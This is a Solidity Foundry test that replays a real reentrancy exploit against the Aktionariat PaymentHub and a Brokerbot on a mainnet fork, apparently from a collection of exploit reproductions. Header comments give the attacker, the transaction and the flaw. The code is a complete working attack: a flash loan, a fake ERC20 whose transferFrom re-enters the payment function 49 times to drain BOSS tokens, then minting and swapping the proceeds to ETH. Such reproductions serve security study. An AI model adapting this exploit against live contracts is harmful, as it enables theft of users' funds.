// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "../basetest.sol";
import "../interface.sol";

// @KeyInfo - Total Lost : ~23.42 ETH (11,125 BOSS tokens)
// Attacker : https://etherscan.io/address/0xb929c7215c0ec8ebad5fbf73b1da63bccfff1896
// Attack Contract : https://etherscan.io/address/0x8916a6ce13722e1452fd8ffd09d568a1a9031258
// Vulnerable Contract : https://etherscan.io/address/0xa537d23a76ec454f0874ad4508794b17ed9be610 (Aktionariat PaymentHub v12)
// Victim Brokerbot : https://etherscan.io/address/0x3e73d3fc22a8637b2c16790aa2c0e2d552d44e69 (Boss Info AG Brokerbot)
// Attack Tx : https://etherscan.io/tx/0x064f951c4c13d2d2d96753d9ad15eadabb4850d184b4ff257048651d48de1b3c
//
// @Analysis
// PaymentHub.payFromERC20AndNotify records the Brokerbot's base currency (ZCHF) balance before calling
// payFromERC20, which invokes transferFrom() on a caller-supplied ERC20 token without a reentrancy guard.
// Using a malicious ERC20 that re-enters payFromERC20AndNotify 49 times (50 nested calls total), the
// attacker sends a single ZCHF payment (2,100.138495 ZCHF) at the deepest frame while swapping negligible
// WETH -> SHIB via Uniswap V3 to satisfy exactOutput(). On unwind, every frame validates against the same
// pre-attack ZCHF balance snapshot (accounting for each inner purchase's refunded change), draining
// 11,125 BOSS tokens. The attacker then pledges the BOSS tokens in Frankencoin MintingHub to mint
// 33,375 ZCHF, repays the flash loan, and swaps the proceeds into ~23.42 ETH.

interface IPaymentHub {
    function payFromERC20AndNotify(
        address brokerbot,
        uint256 amountBase,
        address erc20,
        uint256 amountInMaximum,
        bytes calldata path,
        bytes calldata ref
    ) external returns (uint256 amountIn, uint256 amountOut);

    function approveERC20(
        address erc20In
    ) external;
}

interface IBrokerbot {
    function getPrice() external view returns (uint256);
    function increment() external view returns (uint256);
    function getBuyPrice(
        uint256 shares
    ) external view returns (uint256);
}

interface IMintingHub {
    function clone(
        address parent,
        uint256 _initialCollateral,
        uint256 _initialMint,
        uint40 expiration
    ) external returns (address);
}

interface IUniV3PoolMinimal {
    function flash(
        address recipient,
        uint256 amount0,
        uint256 amount1,
        bytes calldata data
    ) external;
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
}

contract BossInfo_exp is BaseTestWithBalanceLog {
    IPaymentHub constant PAYMENT_HUB = IPaymentHub(0xa537D23a76EC454F0874AD4508794b17eD9BE610);
    IBrokerbot constant BROKERBOT = IBrokerbot(0x3E73d3Fc22A8637b2c16790Aa2c0E2d552d44E69);
    IMintingHub constant MINTING_HUB = IMintingHub(0xDe12B620A8a714476A97EfD14E6F7180Ca653557);
    address constant PARENT_POSITION = 0xAB4F88DcF518dF5544C692088Bf6E754043967a9;

    IERC20 constant ZCHF = IERC20(0xB58E61C3098d85632Df34EecfB899A1Ed80921cB);
    IERC20 constant BOSS = IERC20(0x2E880962A9609aA3eab4DEF919FE9E917E99073B);
    IERC20 constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IWETH constant WETH = IWETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));
    address constant SHIB = 0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE;

    IUniV3PoolMinimal constant POOL_ZCHF_USDT = IUniV3PoolMinimal(0x8E4318E2cb1ae291254B187001a59a1f8ac78cEF);
    IUniV3PoolMinimal constant POOL_ZCHF_WETH = IUniV3PoolMinimal(0x79DC831D556954FBC37615A711df16B0b61Df083);
    IUniV3PoolMinimal constant POOL_USDT_WETH = IUniV3PoolMinimal(0x4e68Ccd3E89f51C3074ca5072bbAC773960dFa36);

    uint160 constant MIN_SQRT_RATIO_PLUS_1 = 4_295_128_740;
    uint160 constant MAX_SQRT_RATIO_MINUS_1 = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

    uint256 constant FLASH_AMOUNT = 2_105_138_495_000_000_000_000;
    uint256 constant INITIAL_PAID = 2_100_138_495_000_000_000_000;
    uint256 constant NUM_CALLS = 50;

    uint256[] private expectedDeltas;
    uint256 private currentDepth;
    bytes private swapPath;

    function setUp() public {
        vm.createSelectFork("mainnet", 26_712_617);
        fundingToken = address(0); // Native ETH
        vm.label(address(PAYMENT_HUB), "PaymentHub");
        vm.label(address(BROKERBOT), "BossBrokerbot");
        vm.label(address(MINTING_HUB), "MintingHub");
        vm.label(address(ZCHF), "ZCHF");
        vm.label(address(BOSS), "BOSS");
        vm.label(address(USDT), "USDT");
        vm.label(address(WETH), "WETH");
        vm.label(SHIB, "SHIB");
    }

    function testExploit() public balanceLog {
        swapPath = abi.encodePacked(SHIB, uint24(3000), address(WETH));

        // Precompute the exact decreasing balance delta expected on each unwinding frame.
        // Frame (NUM_CALLS - 1) unwinds first after transferring INITIAL_PAID ZCHF to the Brokerbot.
        // Each Brokerbot.buy() refunds (paid - cost) back to this contract, lowering the net delta
        // visible to the outer frame by that refunded change.
        expectedDeltas = new uint256[](NUM_CALLS);
        uint256 price = BROKERBOT.getPrice();
        uint256 inc = BROKERBOT.increment();
        uint256 remainingPaid = INITIAL_PAID;

        for (uint256 i = 0; i < NUM_CALLS; i++) {
            uint256 frameIdx = NUM_CALLS - 1 - i;
            expectedDeltas[frameIdx] = remainingPaid;
            (uint256 shares, uint256 cost) = _computeBuy(price, inc, remainingPaid);
            price += shares * inc;
            remainingPaid = cost; // Brokerbot refunded (remainingPaid - cost)
        }

        // Flash loan ZCHF from the Uniswap V3 ZCHF/USDT pool
        POOL_ZCHF_USDT.flash(address(this), FLASH_AMOUNT, 0, "");

        // Swap remaining ZCHF -> USDT -> WETH (outside the flash lock)
        uint256 remainingZchf = ZCHF.balanceOf(address(this));
        POOL_ZCHF_USDT.swap(address(this), true, int256(remainingZchf), MIN_SQRT_RATIO_PLUS_1, "");

        uint256 usdtBal = USDT.balanceOf(address(this));
        POOL_USDT_WETH.swap(address(this), false, int256(usdtBal), MAX_SQRT_RATIO_MINUS_1, "");

        // Unwrap WETH profit to native ETH
        WETH.withdraw(WETH.balanceOf(address(this)));
    }

    function uniswapV3FlashCallback(
        uint256 fee0,
        uint256,
        bytes calldata
    ) external {
        require(msg.sender == address(POOL_ZCHF_USDT), "unauthorized flash");

        // Swap 3 ZCHF -> WETH to fund negligible WETH -> SHIB swaps inside PaymentHub.payFromERC20
        POOL_ZCHF_WETH.swap(address(this), true, 3e18, MIN_SQRT_RATIO_PLUS_1, "");
        WETH.transfer(address(PAYMENT_HUB), 0.002e18);

        // Trigger 50 nested payFromERC20AndNotify calls using this contract as a malicious ERC20
        currentDepth = 0;
        PAYMENT_HUB.payFromERC20AndNotify(address(BROKERBOT), expectedDeltas[0], address(this), 1e18, swapPath, "");

        // Deposit stolen BOSS tokens into Frankencoin MintingHub to mint ZCHF
        uint256 bossBal = BOSS.balanceOf(address(this));
        BOSS.approve(address(MINTING_HUB), type(uint256).max);
        uint256 mintAmount = bossBal * 5e18; // 60% (33,375 ZCHF) to caller, 40% (22,250 ZCHF) to reserve
        MINTING_HUB.clone(PARENT_POSITION, bossBal, mintAmount, uint40(block.timestamp + 30 days));

        // Repay ZCHF flash loan
        ZCHF.transfer(address(POOL_ZCHF_USDT), FLASH_AMOUNT + fee0);
    }

    function uniswapV3SwapCallback(
        int256 amount0Delta,
        int256 amount1Delta,
        bytes calldata
    ) external {
        if (msg.sender == address(POOL_ZCHF_WETH)) {
            if (amount0Delta > 0) ZCHF.transfer(msg.sender, uint256(amount0Delta));
        } else if (msg.sender == address(POOL_ZCHF_USDT)) {
            if (amount0Delta > 0) ZCHF.transfer(msg.sender, uint256(amount0Delta));
        } else if (msg.sender == address(POOL_USDT_WETH)) {
            if (amount1Delta > 0) {
                (bool ok,) = address(USDT)
                    .call(abi.encodeWithSignature("transfer(address,uint256)", msg.sender, uint256(amount1Delta)));
                require(ok, "USDT transfer failed");
            }
        }
    }

    // Malicious ERC20 interface used to re-enter PaymentHub.payFromERC20AndNotify
    function transferFrom(
        address,
        address,
        uint256
    ) external returns (bool) {
        if (currentDepth + 1 < NUM_CALLS) {
            currentDepth++;
            PAYMENT_HUB.payFromERC20AndNotify(
                address(BROKERBOT), expectedDeltas[currentDepth], address(this), 1e18, swapPath, ""
            );
        } else {
            // Deepest frame: transfer the real ZCHF payment once to the Brokerbot
            ZCHF.transfer(address(BROKERBOT), INITIAL_PAID);
        }
        return true;
    }

    function transfer(
        address,
        uint256
    ) external pure returns (bool) {
        return true;
    }

    function _computeBuy(
        uint256 lowestPrice,
        uint256 inc,
        uint256 maxPaid
    ) internal pure returns (uint256 shares, uint256 cost) {
        while (true) {
            uint256 nextCost = cost + lowestPrice + shares * inc;
            if (nextCost > maxPaid) break;
            cost = nextCost;
            shares++;
        }
    }

    receive() external payable {}
}
